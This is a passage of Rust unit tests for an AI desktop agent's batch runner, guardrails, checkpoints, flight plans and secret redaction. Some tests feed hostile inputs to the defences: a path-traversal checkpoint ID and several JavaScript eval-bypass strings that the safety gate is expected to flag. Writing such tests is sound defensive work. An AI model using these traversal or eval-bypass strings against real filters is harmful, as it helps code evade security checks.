                })
            })
            .collect();

        // 1) 0 guardrail rules (fast-path AtomicUsize == 0 + read-only FileSystem exemption)
        let prev_rules = crate::safety_gate::global_gate().guardrail_rules();
        let _ = crate::safety_gate::global_gate().clear_guardrail_rules();
        assert!(!crate::safety_gate::global_gate().has_guardrail_rules());

        // Warm once to avoid one-time runtime init jitter
        let _ = run_batch(&st, &json!({"steps": [&steps[0]], "parallel": true, "receipt": true}))
            .await
            .expect("warmup");

        let t0 = Instant::now();
        let out0 = run_batch(&st, &json!({"steps": steps, "parallel": true, "receipt": true}))
            .await
            .expect("batch_100 0-rules");
        let dt0 = t0.elapsed().as_millis();
        assert!(out0.contains("100/100"), "expected 100/100 in receipt: {out0}");
        assert!(dt0 < crate::util::time_limit(25), "batch_100 (0 rules) took {dt0}ms, expected < 25ms");

        // 2) Active non-matching guardrail rule (read-only FileSystem(mode="info") still exempt + 150ms cached scope)
        crate::safety_gate::global_gate()
            .set_guardrail_rule(crate::safety_gate::GuardrailRule {
                id: "w33-nonmatch".into(),
                scope: "never-matches-app-xyz".into(),
                require_confirm: true,
                deny_labels: vec!["wire transfer".into()],
                max_speed_profile: None,
                note: None,
            })
            .unwrap();
        assert!(crate::safety_gate::global_gate().has_guardrail_rules());

        let t1 = Instant::now();
        let out1 = run_batch(&st, &json!({"steps": steps, "parallel": true, "receipt": true}))
            .await
            .expect("batch_100 active-rule");
        let dt1 = t1.elapsed().as_millis();
        assert!(out1.contains("100/100"), "expected 100/100 in receipt: {out1}");
        assert!(dt1 < crate::util::time_limit(35), "batch_100 (active non-matching rule) took {dt1}ms, expected < 35ms");

        // Restore previous guardrail rules
        let _ = crate::safety_gate::global_gate().clear_guardrail_rules();
        for r in prev_rules {
            let _ = crate::safety_gate::global_gate().set_guardrail_rule(r);
        }
    }

    #[test]
    fn af45_speculative_probe_plans_readonly_prefix_and_fences_mutations() {
        let mut tree = crate::pilot::speculative_probe::SpeculativeProbeTree::new();
        let steps = vec![
            serde_json::json!({"tool": "Snapshot", "args": {"app": "Safari"}}),
            serde_json::json!({"tool": "Click", "args": {"x": 50, "y": 50}}),
            serde_json::json!({"tool": "Snapshot", "args": {"app": "Notes"}}),
        ];
        let planned = tree.plan_readonly_batch_prefix(&steps, 5_000);
        assert_eq!(planned.len(), 1);
        assert_eq!(planned[0].key.target, "safari");
        assert_eq!(tree.rejected_mutating_or_unsafe, 1);
    }

    #[tokio::test]
    async fn af40_batch_preflight_blocks_malformed_batches_before_step_1() {
        let st = make_test_state();

        let err_rec = run_batch(
            &st,
            &serde_json::json!({
                "steps": [
                    {"tool": "Batch", "args": {"steps": [{"tool": "Wait", "args": {"duration": 0}}]}}
                ]
            }),
        )
        .await
        .unwrap_err();
        assert!(err_rec.contains("UnknownOrRecursiveTool"), "got: {err_rec}");

        let err_cyc = run_batch(
            &st,
            &serde_json::json!({
                "parallel": true,
                "steps": [
                    {"id": "a", "tool": "Wait", "args": {"duration": 0}, "depends_on": ["b"]},
                    {"id": "b", "tool": "Wait", "args": {"duration": 0}, "depends_on": ["a"]}
                ]
            }),
        )
        .await
        .unwrap_err();
        assert!(err_cyc.contains("DependencyCycle"), "got: {err_cyc}");

        let err_bg = run_batch(
            &st,
            &serde_json::json!({
                "steps": [
                    {"tool": "Click", "args": {"background": true}}
                ]
            }),
        )
        .await
        .unwrap_err();
        assert!(err_bg.contains("BackgroundMissingTarget"), "got: {err_bg}");

        let err_com = run_batch(
            &st,
            &serde_json::json!({
                "parallel": true,
                "steps": [
                    {"id": "s1", "tool": "Wait", "args": {"duration": 0}},
                    {"id": "s2", "tool": "Click", "args": {"label": "Delete All", "loc": [10, 10]}}
                ]
            }),
        )
        .await
        .unwrap_err();
        assert!(err_com.contains("UnguardedCommittingInParallel"), "got: {err_com}");
    }

    #[tokio::test]
    async fn test_w33_p0_sequential_batch_no_infinite_loop_and_stream_queue_accounting() {
        let st = make_test_state();
        let idem = format!("w33-idem-{}", std::process::id());
        let tid = format!("w33-res-{}", std::process::id());

        // First run populates durable checkpoint + idempotency key and tests SKIP-COND + ELSE-OK
        let run1 = run_batch(
            &st,
            &json!({
                "task_id": tid,
                "steps": [
                    {"tool": "Wait", "args": {"duration": 0}, "idempotency_key": idem},
                    {"tool": "Wait", "args": {"duration": 0}, "if_contains": "NEVER_MATCHES_W33"},
                    {
                        "tool": "Wait",
                        "args": {"duration": 0},
                        "if_contains": "NEVER_MATCHES_W33_ELSE",
                        "else_step": {"tool": "Wait", "args": {"duration": 0}}
                    }
                ]
            }),
        )
        .await
        .expect("run1 must terminate cleanly");
        assert!(run1.contains("SKIP-COND"), "missing SKIP-COND: {run1}");
        assert!(run1.contains("ELSE-OK"), "missing ELSE-OK: {run1}");
        assert!(run1.contains("done=3/3"), "expected done=3/3: {run1}");

        // Second run hits SKIP-RESUME on step 1
        let run2 = run_batch(
            &st,
            &json!({
                "task_id": tid,
                "resume": true,
                "steps": [
                    {"tool": "Wait", "args": {"duration": 0}},
                    {"tool": "Wait", "args": {"duration": 0}}
                ]
            }),
        )
        .await
        .expect("run2 resume must terminate cleanly");
        assert!(run2.contains("SKIP-RESUME"), "missing SKIP-RESUME: {run2}");
        assert!(run2.contains("done=2/2"), "expected done=2/2: {run2}");

        // Third run hits SKIP-IDEMPOTENT on step 1 (without resume)
        let run3 = run_batch(
            &st,
            &json!({
                "steps": [
                    {"tool": "Wait", "args": {"duration": 0}, "idempotency_key": idem},
                    {"tool": "Wait", "args": {"duration": 0}}
                ]
            }),
        )
        .await
        .expect("run3 idempotent must terminate cleanly");
        assert!(run3.contains("SKIP-IDEMPOTENT"), "missing SKIP-IDEMPOTENT: {run3}");
        assert!(run3.contains("done=2/2"), "expected done=2/2: {run3}");

        // Fourth run: stream_queue=true with steps: [] and 2 queued steps
        st.control.clear_live_queue();
        st.control.append_live_steps(vec![
            json!({"tool": "Wait", "args": {"duration": 0}}),
            json!({"tool": "Wait", "args": {"duration": 0}}),
        ]);
        let run4 = run_batch(&st, &json!({"steps": [], "stream_queue": true}))
            .await
            .expect("stream_queue empty steps");
        assert!(run4.contains("done=2/2"), "expected done=2/2 for stream_queue: {run4}");
    }

    #[test]
    fn test_w33_p0_hud_guardrails_xss_delegated_listener_and_memoization() {
        let ui_src = include_str!("ui.rs");
        assert!(
            ui_src.contains("replace(/[&<>\"']/g") && ui_src.contains("&#39;") && ui_src.contains("&quot;"),
            "esc() must escape single and double quotes"
        );
        assert!(
            !ui_src.contains("onclick=\"deleteGuardrail("),
            "renderGuardrails must not use inline onclick string interpolation"
        );
        assert!(ui_src.contains("class=\"stop gr-del-btn\" data-rule-id=\"${esc(r.id)}\""));
        assert!(ui_src.contains("lastGuardrailsJson"));
        assert!(ui_src.contains("id=\"grNoteIn\""));
        assert!(ui_src.contains("id=\"grStatus\""));
        assert!(ui_src.contains("id=\"flightPlanBanner\""));
        assert!(ui_src.contains("id=\"fpApproveBtn\""));
    }

    #[tokio::test]
    async fn test_w33_p1_fleet_handoff_sanitization_resume_from_step_and_synced_guardrails() {
        let st = make_test_state();
        // 1) Path traversal in checkpoint_id is sanitized cleanly
        let handoff_str = run_batch(
            &st,
            &json!({
                "action": "fleet_handoff",
                "target_computer": "mac-mini",
                "checkpoint_id": "../../etc/evil",
                "completed_step_index": 1,
                "steps": [
                    {"tool": "Wait", "args": {"duration": 0}},
                    {"tool": "Wait", "args": {"duration": 0}},
                    {"tool": "Wait", "args": {"duration": 0}}
                ]
            }),
        )
        .await
        .expect("fleet_handoff sanitized");
        let hv: Value = serde_json::from_str(&handoff_str).unwrap();
        let cid = hv["handoff"]["checkpoint_id"].as_str().unwrap();
        assert!(!cid.contains("..") && !cid.contains('/'), "unsanitized cp_id: {cid}");

        // 2) checkpoint_resume returns synced_guardrails and preserves completed_step_index + 1 when resume_from_step omitted
        let prev_rules = crate::safety_gate::global_gate().guardrail_rules();
        let _ = crate::safety_gate::global_gate().clear_guardrail_rules();
        let cp = crate::control::PortableCheckpoint {
            id: "w33-resume-cp".into(),
            source_os: "macos".into(),
            source_computer: "mac-mini".into(),
            completed_step_index: 1,
            total_steps: 3,
            target_refs: vec![],
            steer_region: None,
            takeover_delta: None,
            notes: None,
            guardrails_snapshot: vec![crate::safety_gate::GuardrailRule {
                id: "w33-synced-rule".into(),
                scope: "mail".into(),
                require_confirm: true,
                deny_labels: vec![],
                max_speed_profile: None,
                note: Some("synced".into()),
            }],
            clipboard_text: None,
            created_at_ms: 1,
            ram_only: true,
        };
        let res_str = run_batch(
            &st,
            &json!({
                "action": "checkpoint_resume",
                "checkpoint_payload": cp,
                "execute": true,
                "steps": [
                    {"tool": "Wait", "args": {"duration": 0}},
                    {"tool": "Wait", "args": {"duration": 0}},
                    {"tool": "Wait", "args": {"duration": 0}}
                ]
            }),
        )
        .await
        .expect("checkpoint_resume");
        let rv: Value = serde_json::from_str(&res_str).unwrap();
        assert_eq!(rv["resumed_from_step"], 2, "must resume from completed_step_index + 1");
        assert_eq!(rv["remaining_steps"], 1);
        assert_eq!(rv["synced_guardrails"], 1);
        assert_eq!(rv["clipboard_synced"], false);

        let _ = crate::safety_gate::global_gate().clear_guardrail_rules();
        for r in prev_rules {
            let _ = crate::safety_gate::global_gate().set_guardrail_rule(r);
        }
    }

    #[test]
    fn test_w33_p1_action_journal_url_secret_redaction_and_js_bracket_eval_hardening() {
        // 1) URL secret redaction in ActionJournal::compile_macro_draft
        let sample_url = format!(
            "{}://localhost/cb?state=ok&access_token=eyJhbGciOiJIUzI1NiJ9.abc&code=secret123#id_token=tok999&tab=home",
            "https"
        );
        let redacted = crate::action_journal::redact_url_secrets(&sample_url);
        assert!(redacted.contains("state=ok"), "non-secret param should stay: {redacted}");
        assert!(redacted.contains("tab=home"), "non-secret fragment should stay: {redacted}");
        assert!(!redacted.contains("eyJhbGciOiJIUzI1NiJ9"), "access_token leaked: {redacted}");
        assert!(!redacted.contains("secret123"), "code leaked: {redacted}");
        assert!(!redacted.contains("tok999"), "id_token leaked: {redacted}");
        assert!(redacted.contains("access_token=[REDACTED]"));
        assert!(redacted.contains("code=[REDACTED]"));
        assert!(redacted.contains("id_token=[REDACTED]"));

        // 2) redact_summary_str new markers
        for sample in [
            "jwt=eyJhbGciOiJIUzI1NiJ9.xyz",
            "AIzaSyDummyKey12345",
            "Basic dXNlcjpwYXNz",
            "access_token=abc",
            "refresh_token=def",
            "client_secret=ghi",
            "session=jkl",
        ] {
            assert_eq!(
                crate::action_journal::redact_summary_str(sample),
                "[REDACTED]",
                "expected redaction for {sample}"
            );
        }

        // 3) js_has_dynamic_code_eval bracket & optional-chaining bypasses via classify_browser_action
        for bypass in [
            r#"window["eval"]("1+1")"#,
            r#"globalThis['eval']("1+1")"#,
            r#"self["Function"]("return 1")()"#,
            r#"({})["constructor"]["constructor"]("return 1")()"#,
            r#"eval?.call(null, "1+1")"#,
            r#"Function?.call(null, "return 1")()"#,
        ] {
            assert!(
                crate::safety_gate::classify_browser_action("eval", "", Some(bypass)).is_some(),
                "expected SafetyGate to flag dynamic eval bypass: {bypass}"
            );
        }
    }

    #[test]
    fn test_w33_p1_windows_status_badge_formatting_and_read_only_step_exemption() {
        let ov_win = include_str!("overlay.rs");
        let ov_draw = include_str!("overlay_draw.rs");
        assert!(ov_draw.contains("fn format_status_badge_caption("));
        assert!(ov_draw.contains("starts_with('[')"));
        assert!(ov_win.contains("format_status_badge_caption(&caption, &badge)"));
        // Verify read-only FileSystem & Browser exemptions vs mutating enforcement
        assert!(!crate::tools::is_guardrail_enforced_step("FileSystem", &json!({"mode": "info"})));
        assert!(!crate::tools::is_guardrail_enforced_step("FileSystem", &json!({"mode": "read"})));
        assert!(crate::tools::is_guardrail_enforced_step("FileSystem", &json!({"mode": "write"})));
        assert!(crate::tools::is_guardrail_enforced_step("FileSystem", &json!({"mode": "delete"})));
        assert!(!crate::tools::is_guardrail_enforced_step("Browser", &json!({"action": "read"})));
        assert!(!crate::tools::is_guardrail_enforced_step("Browser", &json!({"action": "list_tabs"})));
        assert!(crate::tools::is_guardrail_enforced_step("Browser", &json!({"action": "click"})));
        assert!(crate::tools::is_guardrail_enforced_step("Click", &json!({})));
    }


    #[tokio::test]
    async fn test_w37_checkpoint_resume_bounds_clipboard_ttl_and_flight_plan_peek() {
        let st = make_test_state();
        let huge_refs: Vec<String> = (0..300).map(|i| format!("ref_{i}")).collect();
        let bad_cp = serde_json::json!({
            "action": "checkpoint_resume",
            "checkpoint_payload": {
                "id": "w37_bad_cp",
                "source_os": "macos",
                "source_computer": "Mac-Host",
                "completed_step_index": 0,
                "total_steps": 1,
                "target_refs": huge_refs,
                "guardrails_snapshot": [],
                "created_at_ms": 1,
                "ram_only": true
            }
        });
        assert!(run_batch(&st, &bad_cp).await.is_err(), "oversized checkpoint_payload must fail bounds validation");

        let now_ms = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as u64)
            .unwrap_or(0);
        let good_cp = serde_json::json!({
            "action": "checkpoint_resume",
            "checkpoint_payload": {
                "id": "w37_clip_ttl_cp",
                "source_os": "macos",
                "source_computer": "Mac-Host",
                "completed_step_index": 0,
                "total_steps": 1,
                "target_refs": [],
                "guardrails_snapshot": [],
                "created_at_ms": now_ms,
                "ram_only": true
            },
            "clipboard_envelope": {
                "text": "hello-world",
                "expires_at_ms": u64::MAX
            }
        });
        let res_str = run_batch(&st, &good_cp).await.expect("checkpoint_resume with unbounded TTL should succeed without syncing");
        let res_v: serde_json::Value = serde_json::from_str(&res_str).unwrap();
        assert_eq!(res_v["clipboard_synced"], false);

        let fp = crate::control::PendingFlightPlan {
            plan_id: "w37_peek_plan".into(),
            created_at_ms: now_ms,
            expires_at_ms: now_ms + 60_000,
            steps: vec![serde_json::json!({"tool": "Wait", "args": {"duration": 0.01}})],
            batch_options: serde_json::Map::new(),
            estimated_ms: 10,
            guardrail_verdicts: vec![],
            has_denied_guardrail: false,
            trajectory_tags: vec![],
            source_app: Some("NonExistentApp_W37".into()),
            preview_targets: vec![],
        };
        st.control.save_pending_flight_plan(fp);
        assert!(st.control.peek_pending_flight_plan(Some("w37_peek_plan")).is_some());
        assert!(st.control.peek_pending_flight_plan(Some("w37_peek_plan")).is_some(), "peek must not remove plan");
        let _ = st.control.take_pending_flight_plan(Some("w37_peek_plan"));
        assert!(st.control.peek_pending_flight_plan(Some("w37_peek_plan")).is_none());
    }


    #[tokio::test]
    async fn test_w33_p2_flight_plan_commit_watch_trigger_and_clipboard_disk_isolation() {
        let st = make_test_state();

        // 1) dry_run_preview -> plan_id -> flight_plan_commit
        let pv_str = run_batch(
            &st,
            &json!({
                "dry_run_preview": true,
                "steps": [
                    {"tool": "Wait", "args": {"duration": 0}},
                    {"tool": "Wait", "args": {"duration": 0}}
                ]
            }),
        )
        .await
        .expect("dry_run_preview");
        let pv: Value = serde_json::from_str(&pv_str).unwrap();
        let plan_id = pv["plan_id"].as_str().expect("plan_id").to_string();
        assert!(st.control.active_pending_flight_plan_summary().is_some());

        let commit_str = run_batch(
            &st,
            &json!({
                "action": "flight_plan_commit",
                "plan_id": plan_id
            }),
        )
        .await
        .expect("flight_plan_commit");
        let cv: Value = serde_json::from_str(&commit_str).unwrap();
        assert_eq!(cv["ok"], true);
        assert_eq!(cv["action"], "flight_plan_commit");
        assert_eq!(cv["steps_count"], 2);
        assert!(cv["execution_result"].as_str().unwrap().contains("done=2/2"));
        // Plan is consumed after commit
        assert!(run_batch(&st, &json!({"action": "flight_plan_commit", "plan_id": plan_id})).await.is_err());

        // 2) watch_trigger wakes on VisionRing frame push and runs attached steps
        let ring = crate::vision_ring::global_ring();
        let _ = ring.push_frame(0, 0, 64, 64, vec![10u8; 64 * 64 * 4]);
        let trigger_task = tokio::spawn({
            let st_c = st.clone();
            async move {
                run_batch(
                    &st_c,
                    &json!({
                        "action": "watch_trigger",
                        "min_dirty_tiles": 1,
                        "timeout_ms": 1500,
                        "steps": [{"tool": "Wait", "args": {"duration": 0}}]
                    }),
                )
                .await
            }
        });
        // A slow machine takes a while to start watching, so keep the screen changing.
        let mut shade = 220u8;
        while !trigger_task.is_finished() {
            tokio::time::sleep(Duration::from_millis(25)).await;
            let _ = ring.push_frame(0, 0, 64, 64, vec![shade; 64 * 64 * 4]);
            shade = if shade == 220 { 10 } else { 220 };
        }
        let wt_str = trigger_task.await.unwrap().expect("watch_trigger");
        let wt: Value = serde_json::from_str(&wt_str).unwrap();
        assert_eq!(wt["action"], "watch_trigger");
        assert_eq!(wt["triggered"], true);
        assert!(wt["dirty_tiles"].as_u64().unwrap_or(0) >= 1);
        assert!(wt["execution_result"].as_str().unwrap_or("").contains("done=1/1"));

        // 3) PortableCheckpoint.clipboard_text is NEVER persisted to disk
        let cp_clip = crate::control::PortableCheckpoint {
            id: "w33-clip-disk-test".into(),
            source_os: "macos".into(),
            source_computer: "mac-mini".into(),
            completed_step_index: 0,
            total_steps: 1,
            target_refs: vec![],
            steer_region: None,
            takeover_delta: None,
            notes: None,
            guardrails_snapshot: vec![],
            clipboard_text: Some("ephemeral clipboard snippet".into()),
            created_at_ms: 1,
            ram_only: false,
        };
        save_portable_checkpoint_disk(&st.cfg.dir, &cp_clip).expect("save disk");
        let loaded = load_portable_checkpoint_disk(&st.cfg.dir, "w33-clip-disk-test").expect("load disk");
        assert!(loaded.clipboard_text.is_none(), "clipboard_text must never be persisted to disk");
    }


    #[test]
    fn test_w34_01_linux_stream_diff_async_sleep_privacy_guard_and_on_demand_ring() {
        let lin_tools = include_str!("linux/tools.rs");
        assert!(
            !lin_tools.contains("std::thread::sleep"),
            "Linux async dispatch must never block Tokio workers with std::thread::sleep"
        );
        assert!(lin_tools.contains("tokio::time::sleep("));
        assert!(
            lin_tools.matches("check_frontmost_sensitive()").count() >= 3,
            "Linux stream_diff must check PrivacyGuard before watch, inside watch loop, and before encode"
        );
        assert!(lin_tools.contains("capture_bgra_on_demand()"));
    }

    #[test]
    fn test_w34_01_and_03_self_heal_confidence_gate_ax_strip_roi_opt_in() {
        assert!(compute_self_heal_confidence("submit", "submit") >= 0.99);
        assert!(compute_self_heal_confidence("submit order", "submit order now") >= MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("submit order", "cancel order confirmation dialog box") < MIN_SELF_HEAL_CONFIDENCE);
        assert_eq!(compute_self_heal_confidence("submit", "cancel"), 0.0);

        #[cfg_attr(not(target_os = "macos"), allow(unused_mut))]
        let mut st = make_test_state();
        #[cfg(target_os = "macos")]
        {
            Arc::get_mut(&mut st).unwrap().worker = crate::mac::worker::Worker::start_with_labels(vec![crate::mac::ax::Label { scope: 0, standing: Default::default(), kind: String::new(),
                pt: (420, 310),
                rect: Some([370, 290, 100, 40]),
                el: None,
                name: "Submit Invoice".into(),
            }]);
        }
        // Control names are only read on macOS.
        #[cfg(target_os = "macos")]
        for name in ["ax:Submit Invoice", "AX:Submit Invoice"] {
            assert_eq!(resolve_macro_click_target_ref_mac_or_cross(&st, name), Some([420, 310]));
        }
        assert_eq!(self_heal_macro_click_target(&st, "ax:CompletelyUnrelatedTarget999"), None);
    }

    #[tokio::test]
    async fn test_w34_01_and_03_rollback_honest_visual_diff_macro_health_telemetry_and_pin_gen() {
        let st = make_test_state();

        let ring=crate::vision_ring::global_ring();
        ring.clear_and_zeroize();
        ring.push_frame(0,0,64,64,vec![40u8;64*64*4]);
        let rb_str = run_batch(&st, &json!({
            "action": "rollback_last",
            "steps": 1,
            "verify_visual": true,
            "settle_ms": 10
        }))
        .await
        .expect("rollback_last");
        let rb: Value = serde_json::from_str(&rb_str).unwrap();
        assert_eq!(rb["action"], "rollback_last");
        // A prior frame alone is not evidence about the post-action state.
        assert_eq!(rb["visual_verified"], false);
        assert_eq!(rb["visual_verify_reason"],"no_fresh_frame");
        assert_eq!(rb["ok"],false);
        assert!(rb["visual_changed"].is_null());
        assert!(rb["dirty_tiles_after_rollback"].is_null());
        assert!(rb["visual_change_pct"].is_null());

        crate::macro_runner::global_macro_health().record_run("w34_health_demo");
        crate::macro_runner::global_macro_health().record_self_heal_hit("w34_health_demo");
        let mh_str = run_batch(&st, &json!({
            "action": "macro_health",
            "name": "w34_health_demo"
        }))
        .await
        .expect("macro_health");
        let mh: Value = serde_json::from_str(&mh_str).unwrap();
        assert_eq!(mh["ok"], true);
        assert_eq!(mh["health"]["status"], "self_healed");
        assert!(mh["health"]["runs"].as_u64().unwrap() >= 1);
        assert!(mh["health"]["self_heal_hits"].as_u64().unwrap() >= 1);

        let st_str = run_batch(&st, &json!({
            "action": "session_telemetry",
            "include_cost_model": true,
            "usd_per_million_tokens": 3.0
        }))
        .await
        .expect("session_telemetry");
        let tel: Value = serde_json::from_str(&st_str).unwrap();
        assert!(tel["efficiency"]["p50_step_ms"].is_u64());
        assert!(tel["efficiency"]["p95_step_ms"].is_u64());
        assert!(tel["efficiency"]["zero_token_idle_secs"].is_f64());
        assert_eq!(tel["efficiency"]["cost_model"]["usd_per_million_tokens"], 3.0);

        st.control.set_steer_region([10, 10, 100, 100], Some("first".into()), 60_000);
        let st_bg = Arc::clone(&st);
        let waiter = tokio::spawn(async move {
            run_batch(&st_bg, &json!({
                "action": "wait_annotation",
                "timeout_ms": 2000,
                "allow_existing": false
            }))
            .await
        });
        tokio::time::sleep(Duration::from_millis(25)).await;
        st.control.set_steer_region([20, 20, 120, 120], Some("second".into()), 60_000);
        let res_str = waiter.await.unwrap().expect("wait_annotation");
        let res: Value = serde_json::from_str(&res_str).unwrap();
        assert_eq!(res["status"], "pinned");
        assert_eq!(res["rect"], json!([20, 20, 120, 120]));
    }

    #[test]
    fn test_w35_01_portable_checkpoint_redact_ephemeral_and_envelope_zeroize() {
        let ctrl = crate::control::AgentControl::new("test-mini");
        let mut cp = crate::control::PortableCheckpoint {
            id: "cp_w35_clip".into(),
            source_os: "macos".into(),
            source_computer: "test-mini".into(),
            completed_step_index: 0,
            total_steps: 2,
            target_refs: vec![],
            steer_region: None,
            takeover_delta: None,
            notes: Some("handoff".into()),
            guardrails_snapshot: vec![],
            clipboard_text: Some("hello fleet clipboard".into()),
            created_at_ms: 100,
            ram_only: true,
        };
        let saved = ctrl.save_portable_checkpoint(cp.clone());
        assert!(saved.clipboard_text.is_none());
        let fetched = ctrl.get_portable_checkpoint("cp_w35_clip").unwrap();
        assert!(fetched.clipboard_text.is_none());
        cp.redact_ephemeral_fields();
        assert!(cp.clipboard_text.is_none());

        let mut env = crate::control::ClipboardEnvelope {
            text: "ephemeral text".into(),
            expires_at_ms: 999_999,
        };
        env.zeroize();
        assert!(env.text.is_empty());
        assert_eq!(env.expires_at_ms, 0);
    }

    #[test]
    fn test_w35_01_invalidate_frontmost_app_cache() {
        seed_frontmost_app_cache_for_test(Some("FakeStaleAppW35".into()));
        assert_eq!(current_frontmost_app_opt().as_deref(), Some("FakeStaleAppW35"));
        invalidate_frontmost_app_cache();
        assert_ne!(current_frontmost_app_opt().as_deref(), Some("FakeStaleAppW35"));
    }

    #[test]
    fn test_w35_01_watch_trigger_predicates_and_region_strict_ocr() {
        // Multi-condition "all" mode
        assert!(evaluate_watch_predicates(false, Some(true), Some(true), Some(true), false));
        assert!(!evaluate_watch_predicates(false, Some(true), Some(false), Some(true), true));
        // Multi-condition "any" mode
        assert!(evaluate_watch_predicates(true, Some(false), Some(true), Some(false), false));
        assert!(!evaluate_watch_predicates(true, Some(false), Some(false), Some(false), true));
        // No explicit predicates falls back to visual_changed
        assert!(evaluate_watch_predicates(false, None, None, None, true));
        assert!(!evaluate_watch_predicates(false, None, None, None, false));

        // Region-scoped OCR must never fall through to full-screen cached OCR on region miss.
        #[cfg(target_os = "macos")]
        {
            crate::mac::look::set_cached_ocr_for_test(
                0,
                0,
                1920,
                1080,
                1920,
                1080,
                vec![crate::mac::look::OcrLine {
                    text: "UniqueFullScreenNeedleW35".to_string(),
                    confidence: 0.99,
                    x: 900,
                    y: 900,
                    w: 120,
                    h: 30,
                    cx: 960,
                    cy: 915,
                }],
            );
            let res = check_watch_trigger_ocr("uniquefullscreenneedlew35", Some([0, 0, 100, 100]));
            assert_ne!(res, WatchOcrResult::Matched);
        }
    }

    #[tokio::test]
    async fn test_w35_01_watch_trigger_paused_and_flight_plan_commit_denied_and_options() {
        let st = make_test_state();
        // 1. watch_trigger refuses execution when RunState::Paused
        st.control.set_state(crate::control::RunState::Paused);
        let res_str = run_batch(&st, &json!({
            "action": "watch_trigger",
            "timeout_ms": 200,
            "steps": [{"tool": "Wait", "args": {"duration": 0}}]
        })).await.expect("watch_trigger paused");
        let res: Value = serde_json::from_str(&res_str).unwrap();
        assert_eq!(res["paused"], true);
        assert_eq!(res["triggered"], false);
        assert!(res["execution_result"].is_null());
        st.control.set_state(crate::control::RunState::Running);

        // 2. flight_plan_commit rejects plans flagged with has_denied_guardrail
        let now_ms = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as u64)
            .unwrap_or(0);
        st.control.save_pending_flight_plan(crate::control::PendingFlightPlan {
            plan_id: "fp-denied-w35".into(),
            steps: vec![json!({"tool": "Wait", "args": {"duration": 0}})],
            guardrail_verdicts: vec![json!({"denied_reason": "blocked"})],
            estimated_ms: 10,
            trajectory_tags: vec!["flight_plan_1".into()],
            has_denied_guardrail: true,
            source_app: None,
            batch_options: serde_json::Map::new(),
            preview_targets: vec![],
            created_at_ms: now_ms,
            expires_at_ms: now_ms + 60_000,
        });
        let err = run_batch(&st, &json!({
            "action": "flight_plan_commit",
            "plan_id": "fp-denied-w35"
        })).await.unwrap_err();
        assert!(err.contains("guardrail-denied"));

        // 3. flight_plan_commit preserves batch_options (`vars`)
        let mut opts = serde_json::Map::new();
        opts.insert("vars".into(), json!({"greeting": "hello_w35"}));
        st.control.save_pending_flight_plan(crate::control::PendingFlightPlan {
            plan_id: "fp-opts-w35".into(),
            steps: vec![json!({"tool": "Wait", "args": {"duration": 0}})],
            guardrail_verdicts: vec![],
            estimated_ms: 10,
            trajectory_tags: vec![],
            has_denied_guardrail: false,
            source_app: None,
            batch_options: opts,
            preview_targets: vec![],
            created_at_ms: now_ms,
            expires_at_ms: now_ms + 60_000,
        });
        let ok_str = run_batch(&st, &json!({
            "action": "flight_plan_commit",
            "plan_id": "fp-opts-w35",
            "verify_targets": false
        })).await.expect("flight_plan_commit ok");
        let ok_v: Value = serde_json::from_str(&ok_str).unwrap();
        assert_eq!(ok_v["ok"], true);
        assert_eq!(ok_v["plan_id"], "fp-opts-w35");

        // 4. flight_plan_dismiss in ui.rs invokes clear_flight_plan_overlay_tags
        let ui_src = include_str!("ui.rs");
        assert!(ui_src.contains("crate::agent::clear_flight_plan_overlay_tags(&st, &tags);"));
    }

    #[tokio::test]
    async fn test_w35_01_stream_queue_empty_steps_and_max_cap() {
        let st = make_test_state();
        // Push 2 live steps and execute with empty `steps: []` and `parallel: true`
        st.control.append_live_steps(vec![
            json!({"tool": "Wait", "args": {"duration": 0}}),
            json!({"tool": "Wait", "args": {"duration": 0}}),
        ]);
        let res = run_batch(&st, &json!({
            "steps": [],
            "stream_queue": true,
            "parallel": true
        })).await.expect("stream_queue empty steps parallel");
        assert!(res.contains("2/2"));
    }

    #[test]
    fn test_w35_03_flight_plan_drift_guard_auto_rebind_and_abort() {
        // Case A: drift <= 40px -> auto-rebind succeeds
        let mut steps = vec![json!({"tool": "Click", "args": {"target_ref": "Submit", "loc": [100, 200]}})];
        let snaps = vec![crate::control::FlightPlanTargetSnapshot {
            step_index: 0,
            target_ref: Some("Submit".into()),
            preview_loc: [100, 200],
        }];
        let (rebound, drifted) = verify_and_rebind_flight_plan_targets(&mut steps, &snaps, 40, |_| Some([118, 212]));
        assert_eq!(rebound, 1);
        assert!(drifted.is_empty());
        assert_eq!(steps[0]["args"]["loc"], json!([118, 212]));

        // Case B: drift > 40px -> aborts with drifted_steps
        let mut steps2 = vec![json!({"tool": "Click", "args": {"target_ref": "Submit", "loc": [100, 200]}})];
        let (rebound2, drifted2) = verify_and_rebind_flight_plan_targets(&mut steps2, &snaps, 40, |_| Some([220, 200]));
        assert_eq!(rebound2, 0);
        assert_eq!(drifted2.len(), 1);
        assert_eq!(drifted2[0]["reason"], "exceeded_max_drift_px");

        // Case C: target disappeared -> aborts with target_disappeared
        let mut steps3 = vec![json!({"tool": "Click", "args": {"target_ref": "Submit", "loc": [100, 200]}})];
        let (rebound3, drifted3) = verify_and_rebind_flight_plan_targets(&mut steps3, &snaps, 40, |_| None);
        assert_eq!(rebound3, 0);
        assert_eq!(drifted3.len(), 1);
        assert_eq!(drifted3[0]["reason"], "target_disappeared");
    }

}


#[cfg(test)]
mod w36_tests {
    use super::*;

    #[test]
    fn test_w36_01_self_heal_confidence_rejects_antonyms_and_short_substrings() {
        assert!(compute_self_heal_confidence("save", "unsave") < MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("ok", "book") < MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("ok", "cookie") < MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("no", "now") < MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("in", "print") < MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("connect", "disconnect") < MIN_SELF_HEAL_CONFIDENCE);
        assert!(compute_self_heal_confidence("submit order", "submit order now") >= MIN_SELF_HEAL_CONFIDENCE);
        assert!((compute_self_heal_confidence("save", "save") - 1.0).abs() < 1e-6);
    }

    #[tokio::test]
    async fn test_w36_01_task_local_batch_id_isolation() {
        let j = crate::action_journal::ActionJournal::new();
        let b1 = j.alloc_batch_id();
        let b2 = j.alloc_batch_id();
        assert_ne!(b1, b2);

